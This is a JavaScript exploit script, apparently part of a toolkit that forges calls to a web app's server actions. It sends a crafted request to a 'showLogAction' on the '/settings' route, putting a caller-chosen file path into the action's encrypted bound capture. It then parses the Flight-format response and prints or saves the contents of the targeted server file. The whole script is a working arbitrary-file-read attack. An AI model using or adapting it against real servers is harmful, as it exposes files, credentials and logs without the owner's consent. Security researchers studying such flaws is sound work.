import { callOperatorAction, option } from './common.mjs'
import { params } from './params.mjs'
import * as path from 'path'
import * as fs from 'fs/promises'

process.env.NODE_ENV = 'production'

const base = option('--base', params.baseUrl).replace(/\/$/, '')
// The showLogAction now captures `logPath`, so the read target travels in the
// encrypted Flight capture instead of being a server-side constant. The action
// ID comes from extract-params.mjs (params.logActionId); override with --action-id.
const actionId = option('--action-id', params.logActionId)
const readPath = option('--path', 'log/capture.log')
const writePath = option('--write', null)
if (!actionId) throw new Error('Set logActionId in forge/params.mjs (run extract-params.mjs)')

// The action signature is (a) — a single bound capture, no extra client value.
const response = await callOperatorAction({
	base,
	path: '/settings',
	actionId,
	capture: [readPath],
	args: [],
	params
})

const responseText = await response.text()
if (!response.ok) throw new Error(`Action rejected (${response.status}): ${responseText.slice(0, 600)}`)

// The action returns { content } / { error }. The model row holds that object;
// large file content lands in a separate length-prefixed text row (`N:T<hexlen>,...`).
function flightRow(text, id) {
	const marker = `\n${id}:`
	const start = text.startsWith(`${id}:`) ? `${id}:`.length : text.indexOf(marker) + marker.length
	return text.slice(start)
}
const modelMatch = responseText.match(/^0:(\{.*)$/m)
if (!modelMatch) throw new Error(`Could not locate model row: ${responseText.slice(0, 300)}`)
const envelope = JSON.parse(modelMatch[1])
const modelJson =
	typeof envelope.a === 'string' && envelope.a.startsWith('$@')
		? flightRow(responseText, envelope.a.slice(2))
		: envelope.a
const model = JSON.parse(modelJson)
if (model.error) throw new Error(`error: ${model.error}`)

if (writePath) {
	await fs.writeFile(path.resolve(writePath), Buffer.from(model.content))
}

console.log(Buffer.from(model.content).toString())
